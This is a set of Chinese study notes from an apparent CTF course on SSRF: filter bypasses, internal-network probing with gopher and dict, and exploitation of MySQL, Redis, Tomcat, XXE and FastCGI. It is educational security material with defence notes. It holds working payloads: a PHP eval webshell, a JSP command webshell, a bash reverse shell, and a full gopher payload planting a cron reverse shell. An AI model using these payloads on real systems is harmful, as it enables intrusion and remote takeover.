---
title: SSRF 学习笔记：基础、绕过与内网服务利用
categories:
  - 2026极客
  - Web
tags:
  - SSRF
  - gopher
  - 伪协议
  - 内网服务
description: web 知识笔记
abbrlink: f9880b6e
date: 2027-01-02 17:40:00
---

<!-- more -->

## 1. SSRF 基础

- SSRF（Server-Side Request Forgery，服务端请求伪造）：服务端按用户可控的 URL 发起请求，把请求打到内网或本机资源
- **原理**
  - 互联网分公网与私网，内网存放私密服务，边界有 NAT 与防火墙拦截外部直接访问
  - 公网服务器与内网互通，被当作访问内网的中介
- **产生原因**
  - URL 参数没有严格限制、审查、过滤
  - 公网服务器能同时访问内外网
  - 防火墙信任服务器主动发起的流量，不拦截出站请求
- **常见场景**
  - 图片、文件加载与处理：输入图片 URL，服务器访问并下载到本地
  - URL 预览、网页抓取：分享链接后自动生成标题和缩略图，对 URL 发起请求
  - 漏洞扫描、网站检测类功能
  - 代理与转发服务
    - 在线翻译：输入 URL，服务器抓取网页内容再调翻译 API
    - 网页代理：输入 URL，服务器代为请求并返回网页内容
- **按回显分类**
  - 回显型：响应直接返回给前端，读文件、查数据最直接
  - 半回显型：只回部分内容、错误或长度
  - 盲打型：无回显，需要外带（DNSLog、HTTP 回连）或时间盲注
- **内网地址段与常见服务**
  - 私网段：`10.0.0.0/8`、`172.16.0.0/12`、`192.168.0.0/16`
  - 本机与链路本地：`127.0.0.0/8`、`169.254.0.0/16`，云元数据在 `169.254.169.254`
  - 常见内网端口：

| 端口 | 服务 | 典型利用 |
| --- | --- | --- |
| 80 / 8000 / 8888 | Web | 目录扫描、访问内网接口、未授权后台 |
| 3306 | MySQL | 未授权查询、文件写入、UDF 提权 |
| 6379 | Redis | 未授权写 webshell、SSH 公钥、计划任务 |
| 9000 | PHP-FPM | FastCGI 协议注入，执行 PHP 代码 |
| 8080 | Tomcat | PUT 写 JSP、Manager 弱口令部署 war |
| 8009 | AJP | Ghostcat 文件读取/包含 |
| 2375 | Docker API | 未授权创建容器挂载宿主机 |
| 9200 / 11211 | Elasticsearch / Memcached | 未授权读写、RCE |

- **防御**
  - 只允许 http/https，禁掉 file、gopher、dict 等协议
  - 解析域名后对 IP 做校验，十进制、八进制、十六进制、IPv6 都要归一化，连接时用校验过的 IP
  - 禁止自动跟随跳转，或每次跳转重新校验
  - 限制可请求端口，对出站流量做 ACL

## 2. 绕过

### 环回地址与进制变形

- 过滤 `127.0.0.1`、`localhost` 时，换成同一地址的其它写法
- **原理**
  - `127.0.0.1` 是点分十进制写法，IP 实际是一个 32 位整数
  - 解析函数会把整数、八进制、十六进制、省略段还原成同一个 IP
- 常见写法（都指向 `127.0.0.1`）：

| 形式 | 写法 |
| --- | --- |
| 十进制整数 | `2130706433` |
| 十六进制 | `0x7f000001`、`0x7f.0.0.1` |
| 八进制 | `017700000001`、`0177.0.0.1` |
| 省略段 | `127.1`、`127.0.1` |
| 通配本机 | `0`、`0.0.0.0` |

- 进制变形：常见解析函数（`inet_aton`、curl）认十进制、八进制（`0` 前缀）、十六进制（`0x` 前缀）；`0b` 二进制前缀不是标准 IP 写法，只有应用自己按二进制解析时才成立
- **省略规则**：地址允许 1–4 段，前面每段 8 位，最后一段吃掉剩余位数
  - 一段把 32 位全给最后一段，两段为 8+24，三段为 8+8+16，四段为 8×4
  - `127.1` 补全为 `127.0.0.1`，`127.0.1` 也是 `127.0.0.1`
- **IPv6**：开启 IPv6 支持时 `::1` 也是本机，URL 中写作 `[::1]`；`[::ffff:127.0.0.1]` 是 IPv4 映射地址
- 阶段二 `hostbypass` 关过滤了 `127.0.0.1` 与 `localhost`，页面提示可用 `0 | 0.0.0.0 | 127.1 | 0x7f.0.0.1 | 0177.0.0.1` 这几种写法
- 补充：大小写混写（`LocalHost`）、末尾加点（`127.0.0.1.`）、URL 编码等也常被用来绕过简单关键词过滤

### 302 重定向

- 对 IP 地址过滤更严时，让 SSRF 先访问一个不被拦截的公网地址，公网服务器返回 302，`Location` 指向内网目标，SSRF 跟随跳转到内网
- **原理**
  - 输入被限制时再找第二个中介（公网服务器）来达到目的
  - `Location` 是交给 SSRF 服务器去请求的，访问的是它自己的 `127.0.0.1`，不需要公网服务器能连对方内网
- 写跳转页面：
  - `cat shell.php`：查看写的文件内容
  - `<?php header('Location: http://127.0.0.1/flag.php');`：告诉 SSRF 重定向到目标地址
  - `php -S 0.0.0.0:8080 shell.php`：PHP 内置服务器执行指定文件
  - `python -m http.server 8080` 不行：只做纯文本传输，不解析 PHP，不会输出 `Location` 头
- **端口映射 / 内网穿透**
  - 公网无法直接访问内网；在公网服务器做端口转接配置，把访问特定端口的流量原样转到内网指定端口（frp、ngrok 等内网穿透同理）
  - 这样 SSRF 访问公网地址时就能命中自己写的重定向页面；302 只需要回一个响应头，直接在公网 VPS 跑 PHP 即可
- 补充：SSRF 客户端需允许跟随跳转，curl 要加 `-L`，部分 HTTP 封装库默认跟随

### DNS 重绑定

- 适用场景：应用先解析请求的域名，判断 IP 是内网就拦截，否则才发请求
- 302 重定向与环回地址绕过都失效时，考虑 DNS 重绑定
- **原理**：利用两次 DNS 解析中间的空隙
  - 第一次解析：校验域名对应的 IP 是否合法，返回公网 IP 放行
  - 第二次解析：应用真正发起请求时再次解析，返回 `127.0.0.1`
  - 在间隙里更换域名背后的 IP，让校验和访问拿到不同结果
- TTL 设成 0 最理想，第一次解析后立刻换 IP；这里只做了理论了解，未实操

## 3. 内网探测与伪协议

阶段一的前置知识点，几个核心伪协议层层递进，逐步拿到内部信息。

### file 协议读文件

- 格式：`file:///etc/passwd`
- 作用：从文件系统读取文件内容，跟在本地磁盘找文件类似，输入路径取信息
- 常用文件：
  - `file:///etc/hosts`：看主机名与 IP 映射；靶机里能直接看到本机 IP，从而拿到网段线索
  - 只回显一个 IP 也能推网段：内网多用 `/24` 掩码，前三位固定，最后一位 1–254
  - `file:///proc/net/arp`：ARP 缓存，记录与本机通信过的 IP，动态更新，能拿到一批一定存活的主机
  - `file:///proc/net/fib_trie`：路由/转发表，作用与 ARP 表差不多

### Burp 扫描存活主机

- 只靠 ARP 表拿到的主机不够，要拿全部存活主机时用 Burp Intruder 扫
- **原理**：不需要知道 IP 上开了什么服务，只让 SSRF 服务器做出访问动作，存活主机就会响应，这次访问还会被记进 ARP 文件
- 方法：拦截发出的请求送到 Intruder，高亮要改的最后一段，Attack type 选 Sniper（狙击），设置首位和步长后 Start attack

### dict 协议探测端口

- 同功能的 ftp 伪协议扫描时间过长，改用 dict
- 格式：`dict://ip:port`
- 作用：找到存活主机 IP 后，向指定端口发请求并返回连接情况，用来找开放端口
- Burp 扫描：Attack type 选 Cluster bomb（集束炸弹）做排列组合，第一组放存活主机 IP，第二组导入常见端口字典
- 响应判断：
  - 响应时长：端口开没开都太快，几乎没差别，无法判断
  - 长度（Length）：可访问与被拒返回的字符串长度不同，清一色相同长度多是统一的拒绝模板
  - 响应内容：不确定就发到 Repeater 直接看响应体
- `/info`：拿到开放端口后，用 `dict://ip:port/info` 把服务详细信息回显出来

### http 协议探测目录

- 格式：`http://ip/文件.后缀`
- 作用：找到开放端口后，看端口上开了什么服务、有哪些目录文件
- Burp 扫描：Sniper 加常见字典

### gopher 协议构造请求

- 格式：`gopher://<host>:<port>/<gopher-path>`，payload 写在 `/_` 之后
- 默认端口 70；向 80、3306、6379 等端口提交数据时要显式写端口
- 注意点：
  - gopher 不转发第一个字符，payload 前要放一个填充位（通常用 `_`）保证数据完整
  - 报文要做 URL 编码：每个字节写成 `%XX`
  - 通常要编码两次：第一次是发给 SSRF 页面时由页面自动编码，第二次是 SSRF 服务器把数据发给内网目标时的编码；经过 SSRF 中转会解码一次，两次编码才能让内网收到正确字节
  - GET：伪装成正常 GET 报文，请求行 `GET /name.php?name=qj HTTP/1.1`、`Host`、末尾空行，换行用 `%0D%0A`
  - POST：比 GET 多 `Content-Type` 与 `Content-Length`，长度必须与实际正文一致，少了会漏字符；请求头后空行，再写正文
- 示例（阶段二的 POST 练习）：

```http
POST /ssrf.php HTTP/1.1
Host: 127.0.0.1:18083
Content-Length: 7
Content-Type: application/x-www-form-urlencoded

name=qj
```

- 把报文按字节 URL 编码两次后套进 `gopher://127.0.0.1:18083/_`
- 为什么用 gopher：SSRF 页面通常只能 GET 一个 URL，不能向内网 POST，也发不了二进制协议；gopher 让 SSRF 服务器按字节把任意内容交给内网服务

## 4. 内网服务利用

### 工具准备

- tcpdump：Linux 抓包工具，命令行使用
- Wireshark：图形化分析 pcap
- Gopherus（`gopherus3`）：生成各服务的 gopher payload
- 原理前置：TCP 三次握手

![Wireshark 与 Npcap 安装完成](01-wireshark-install.png)

![gopherus3 支持的模块与参数](02-gopherus3-help.png)

- `gopherus3 --exploit` 可选模块：mysql、fastcgi、redis、smtp、zabbix 等
- 常用参数：`--host`、`--port`、`--verbose`、`--dump`

### MySQL（3306）

- 端口 3306，MySQL 协议是二进制流
- **原理**
  - MySQL 是有状态协议，需要多次交互，SSRF 只能一次次单向发请求，没法与内网 MySQL 完整对话
  - 做法：对本地 MySQL 的一次完整会话录音（抓包），把报文改造成 payload 重放；或用 Gopherus 按账号密码直接生成认证报文
- **抓包录制**
  - 终端 A 开抓包：

```bash
tcpdump -i lo port 3306 -w qianjing.pcapng
```

  - `-i lo`：本地回环网卡（loopback，127.0.0.1）
  - `port 3306`：只抓 MySQL 端口
  - `-w`：写入 pcap 文件
  - 终端 B 连本地 MySQL 并发一条语句让它回包：

```bash
mysql -h127.0.0.1 -uroot --ssl-mode=DISABLED -e "show databases;"
```

  - `-h 127.0.0.1`：强制走 TCP，默认走本地 socket 文件不过网卡，抓不到包
  - `--ssl-mode=DISABLED`：关掉 SSL 加密，否则抓到的是密文；gopher 也无法完成 TLS 握手
  - `-e`：执行语句，让 MySQL 回应，记录完整 TCP 流
  - 输入密码时终端不回显，属于安全设置；靶场环境里是未授权/空密码
- **Wireshark 处理**
  - 打开 pcapng，过滤 `tcp.stream eq 0` 做 TCP 分流
  - 红色是客户端发给 3306 的请求，蓝色是服务端返回
  - 选客户端到 3306 的通信，`Follow` 后把显示格式改为原始数据（Raw）
  - 去掉换行符：gopher 是 URL，HTTP 解析器会把裸换行当请求结束标志，截断后面的数据
  - 再做 URL 编码：在十六进制原数据每两个字符之间加 `%`，用脚本按步长 2 切片：

```python
import sys

def results(s):
    a = [s[i:i+2] for i in range(0, len(s), 2)]
    return "curl gopher://127.0.0.1:3306/_%" + "%".join(a)

if __name__ == "__main__":
    s = sys.argv[1]
    print(results(s))
```

  - 输出的 URL 把 IP 改成目标 IP 后发送
  - 剩下的查库查表字段与 SQL 注入的语句一样
- **未授权查询**
  - 只是把执行语句换掉，没有新知识；root 空密码时可直接查 `show databases;` 等
- **未授权文件写入**
  - 先查写入路径：`show variables like '%secure%';`（看 `secure_file_priv`）
  - `secure_file_priv` 为空表示不限路径，为 NULL 禁止，为指定目录则只能写该目录
  - `SELECT ... INTO OUTFILE '路径'` 写文件（内容会被转义并补行尾）；`INTO DUMPFILE '路径'` 原样写二进制，适合 `.so` 这类文件
  - 在允许的路径下写 webshell 或 UDF
- **UDF 提权**
  - 起手先查插件目录：`show variables like '%plugin%';` 或 `select @@plugin_dir;`，阶段二靶场返回 `plugin_dir=/usr/lib/mysql/plugin/`
  - 准备 `.so` 文件（动态链接库，如 lib_mysqludf_sys，提供 `sys_eval`），用 Python 脚本转成十六进制，防止 SQL 把二进制当文本解析出错
  - 用 Gopherus 构造写入语句，形如：`SELECT 0x... INTO DUMPFILE '/usr/lib/mysql/plugin/udf.so';`
  - 创建自定义函数：`CREATE FUNCTION sys_eval RETURNS STRING SONAME 'udf.so';`
    - 加载 `udf.so`，从中取出 `sys_eval` 函数，返回类型为字符串
    - `sys_eval` 内部调用系统 `system()` / `popen()`，执行命令并返回结果
  - 调用：`SELECT sys_eval('ls -la /');`，阶段二靶场里 Gopherus 生成的就是这条
  - 条件：MySQL 进程对插件目录有写权限（常见是 root 启动）、`secure_file_priv` 允许、`.so` 版本与目标匹配
  - 收尾：`DROP FUNCTION sys_eval;`
- **补充**
  - `general_log` 写马：`SET GLOBAL general_log_file='.../shell.php'; SET GLOBAL general_log=ON; SELECT '<?php ...?>';`（需 FILE 权限）
  - 认证包与 salt 有关，跨实例直接重放不保证成功，Gopherus 是按账号密码重新生成认证过程的

### Redis（6379）

- 端口 6379；默认无认证，有 `requirepass` 时才要 `AUTH 密码`
- **原理**
  - Redis 能把内存数据持久化保存到硬盘（RDB 快照），利用这点把恶意内容写进文件
  - 写盘由 `SAVE` 触发，落到 `dir` 目录下的 `dbfilename` 文件
- **信息收集**
  - `dict://127.0.0.1:6379/info`：探测端口上是否开了 Redis，并看版本、os、端口、config_file 等；dict 协议里 `:` 相当于空格，用来分隔命令与参数
  - `dict://127.0.0.1:6379/config:get:dir`：看当前保存路径
  - `dict://127.0.0.1:6379/config:get:dbfilename`：看当前保存文件名
- **未授权写 webshell**
  - 前提：目标主机有 Web 服务（Nginx、Apache、PHP-FPM 等，可用 info 看），且 Web 目录可写
  - 改写入目录：`config set dir /var/www/html`
  - 改文件名：`config set dbfilename shell.php`
  - 写键值：`set x "\n\n<?php @eval($_POST['cmd']);?>"`
    - `set` 是 Redis 写入命令
    - 两个 `\n` 把 Redis 写文件时开头自带的 RDB 二进制乱码与恶意代码隔开，避免被当成垃圾文本
    - 双引号包住值，防止值里的空格把命令截断
  - 保存：`save`（容易漏，不保存不会落盘）
- **未授权写 SSH 公钥**
  - 改目录：`config set dir /root/.ssh/`
  - 改文件名：`config set dbfilename authorized_keys`，把文件伪装成公钥文件
  - 塞入公钥：`set x "\n\nssh-rsa 公钥内容\n\n"`
  - 保存：`save`
  - 登录：`ssh -i 私钥 root@靶机IP`（只做了理论了解，未实操）
  - 前提：Redis 有权限写 `/root/.ssh/`（通常要 root 运行）
- **未授权计划任务反弹 shell**
  - 前提：目标主机是 Linux 且运行 cron；反弹还要目标能回连监听端（有公网 IP、同处一个内网，或做端口映射/内网穿透）
  - 概念：
    - 计划任务（Cron）：定时器，cron 目录下放文件，系统按文件里写的时间执行命令
    - 反弹 shell：正向连接被 WAF 拦时，让服务器主动弹出来连我们
  - 步骤：
    - 监听：云服务器公网 VPS，或内网穿透，`nc -lvnp 端口`
    - 清旧数据：`flushall`，防止旧数据干扰
    - 关压缩：`config set rdbcompression no`，否则写入的文本会被 RDB 压缩成 cron 读不懂的内容
    - 写入：`set x "\n\n* * * * * /bin/bash -i >& /dev/tcp/IP/port 0>&1\n\n"`
      - `* * * * *` 是分、时、日、月、周，五个星号表示每分钟执行一次
      - `/bin/bash -i` 启动交互模式 bash
      - `>& /dev/tcp/IP/port`：stdout、stderr 重定向到这条 TCP 连接
      - `0>&1`：把这条连接收到的数据当成 bash 的输入
    - 改目录：`config set dir /var/spool/cron/`（Debian/Ubuntu 在 `/var/spool/cron/crontabs/`）
    - 改文件名：`config set dbfilename root`（以 root 权限执行）
    - 保存：`save`
  - 结尾也要两个换行：cron 按行读，末尾没有换行最后一行可能不完整，还会和 RDB 末尾的二进制粘在一起；PHP 那处因为 `?>` 会结束解析，后面不需要严格闭合
  - 原文完整 payload：

```
gopher://IP:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%2414%0D%0Ardbcompression%0D%0A%242%0D%0Ano%0D%0A%2A3%0D%0A%243%0D%0Aset%0D%0A%241%0D%0Ax%0D%0A%2464%0D%0A%0A%0A%2A%20%2A%20%2A%20%2A%20%2A%20bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2Fhost.docker.internal%2F4444%200%3E%261%0A%0A%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%243%0D%0Adir%0D%0A%2416%0D%0A%2Fvar%2Fspool%2Fcron%2F%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%2410%0D%0Adbfilename%0D%0A%244%0D%0Aroot%0D%0A%2A1%0D%0A%244%0D%0Asave%0D%0A
```

- **补充**
  - 主从复制 RCE：Redis 4.x/5.x 用 `SLAVEOF` 指向恶意 master 同步数据，再用 `MODULE LOAD` 加载 `.so`（redis-rogue-server 等工具）
  - 常见失败点：Redis 以非 root 运行，写不进 `/var/spool/cron/`、`/root/.ssh/`；`CONFIG`、`SLAVEOF` 被 `rename-command` 禁用
  - `protected-mode yes`、没设密码、也没 bind 指定网卡时，Redis 只接受本机连接，SSRF 打本机 6379 正合适

### Tomcat（8080）

- 端口 8080；思路是绕过验证实现任意文件上传
- **PUT 写马**
  - 默认 `DefaultServlet` 的 `readonly=true` 不允许 PUT/DELETE；能打的是 `readonly=false` 等配置不当的环境（CVE-2017-12615，7.0.0–7.0.81）
  - 请求格式：

```http
PUT /shell.jsp/ HTTP/1.1
Host: IP:8080
Content-Length: 据实际情况

jsp 文件内容
```

  - `shell.jsp/` 末尾的斜杠是绕过限制的写法；Windows 下还可试 `shell.jsp::$DATA`、`shell.jsp%20`
  - JSP 一句话木马：

```jsp
<%
    // 请求获取 command 变量 "cmd"
    String command = request.getParameter("cmd");

    if(command != null)
    {
        // exec 执行变量 "cmd" 内容
        java.io.InputStream in = Runtime.getRuntime().exec(command).getInputStream();

        int a = -1;
        byte[] b = new byte[2048];

        out.print("<pre>");
        while((a=in.read(b))!=-1)
        {
            out.println(new String(b));
        }
        out.print("</pre>");
    } else {
        out.print("format: xxx.jsp?cmd=Command");
    }
%>
```

  - 解析：GET 传 `cmd` 参数赋给 `command`，`Runtime.getRuntime().exec()` 执行，`out.print` 把结果回显到页面
  - 这段代码用 `new String(b)` 固定输出 2048 字节（末包不满时带空字符），回显会夹乱码；写成 `new String(b, 0, a)` 才干净
  - 写入成功后访问 `http://IP:8080/shell.jsp?cmd=cat%20/flag`
- **补充**
  - Manager 后台：`/manager/html` 弱口令（tomcat/tomcat 等）→ 上传 war 包部署 webshell
  - AJP 连接器 8009：Ghostcat（CVE-2020-1938），可读取应用目录文件，配合文件包含或上传可 RCE
  - 识别：默认错误页、`Server: Apache-Coyote/1.1`

### XXE（80）

- 端口 80 / Web XML 接口；本质是任意文件读取
- **原理**
  - XML 允许用 `<!DOCTYPE>` 声明 DTD，用 `<!ENTITY 名称 SYSTEM "URI">` 定义外部实体
  - 文档里引用 `&名称;` 时，解析器会读取 `URI` 的内容并代入
  - 回显解析结果时就能把文件读出来；`URI` 写 `http://` 则变成 SSRF
- 报文格式：

```http
POST /实际文件 HTTP/1.1
Host: 实际IP
Content-Type: application/xml;charset=utf-8
Content-Length: 据实际情况

<!DOCTYPE user [
<!ENTITY 变量名 SYSTEM "file:///etc/flag">]>
<user><username>&变量名;</username><password>&变量名;</password></user>
```

- 解析：在请求体里用 `<!ENTITY>` 定义变量并赋值，在回显位用 `&变量名;` 调用；`Content-Type` 要是 `application/xml`，`Content-Length` 按实际正文长度
- **利用面（补充）**
  - 文件读取：`file:///etc/passwd`
  - SSRF：`SYSTEM "http://内网地址/"`
  - 盲打 OOB：回显被吞时用外部 DTD + 参数实体把文件内容外带到攻击者服务器
  - 命令执行：PHP 装了 expect 扩展时可用 `expect://id`
  - DoS：Billion Laughs 实体递归膨胀
- **触发条件**：应用解析 XML 且开启外部实体加载；`application/xml`、`text/xml`、SOAP、XML-RPC、Office 文档解析都可能是入口；libxml2 2.9+ 默认不加载外部实体，需要显式开启
- **防御**：禁用 DTD/外部实体（Java 设 `disallow-doctype-decl`，libxml 不开 `LIBXML_NOENT`、`LIBXML_DTDLOAD`），过滤 `<!DOCTYPE`、`ENTITY`、`SYSTEM`

### FastCGI（9000）

- 端口 9000；FastCGI 是 Nginx 与 PHP 之间的通信协议
- **原理**
  - Nginx 收到 `.php` 请求后，按 FastCGI 协议转给 PHP-FPM（常见 `127.0.0.1:9000` 或 unix socket）
  - 9000 端口直接暴露在内网时，可绕过 Nginx 直接构造底层 FastCGI 数据包发给 PHP-FPM，强行让它执行任意 PHP 代码
- **协议结构（补充）**
  - 每条记录 8 字节头：version、type、requestId、contentLength、paddingLength、reserved，后接内容
  - 请求流程：`FCGI_BEGIN_REQUEST` → `FCGI_PARAMS`（CGI 名值对）→ `FCGI_STDIN`（请求体）
  - 关键参数：`SCRIPT_FILENAME` 指向服务器上存在的 `.php` 文件；`PHP_VALUE`、`PHP_ADMIN_VALUE` 可覆盖 php.ini 配置
- **利用方式（补充）**
  - `SCRIPT_FILENAME` 设为 `/var/www/html/index.php`，`PHP_VALUE` 设 `auto_prepend_file=php://input`，请求体放 PHP 代码，被包含后提前执行
  - 或 `PHP_ADMIN_VALUE` 设 `allow_url_include=On` 加 `auto_prepend_file=data://text/plain;base64,...`
  - 限制：`security.limit_extensions` 默认只允许 `.php`，`SCRIPT_FILENAME` 要用真实存在的 .php 文件；FPM 监听地址与 `listen.allowed_clients` 要允许访问
- **Gopherus 生成**
  - `gopherus3 --exploit fastcgi`
  - 提示输入服务器上确定存在的 `.php` 文件（默认 `/usr/local/lib/php/pearcmd.php`）和要执行的命令（如 `id`）
  - 生成 `gopher://127.0.0.1:9000/_%01%01%00%01...` 形式的 payload，发给 9000 端口
